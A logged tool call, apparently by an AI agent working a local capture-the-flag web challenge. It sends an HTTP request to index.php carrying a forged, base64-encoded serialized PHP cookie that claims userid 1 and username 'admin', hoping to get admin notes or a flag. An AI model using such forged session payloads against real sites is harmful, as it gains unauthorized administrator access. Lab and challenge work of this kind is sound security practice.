# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 伪造userid=1的data Cookie访问index.php

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s，携带伪造data Cookie(userid=1)访问index.php，若返回admin笔记或flag则越权成功","directly_call_identifier":"forged_cookie_userid1_access","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=c60b15fd3e7e543f278681a2963a0331; data=TzoxMToiVXNlclByb2ZpbGUiOjI6e3M6NjoidXNlcmlkIjtpOjE7czo4OiJ1c2VybmFtZSI7czo1OiJhZG1pbiI7fQ%3D%3D","https":"auto","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32768/index.php"},"human_readable_thought":"伪造userid=1的data Cookie访问index.php"}
```

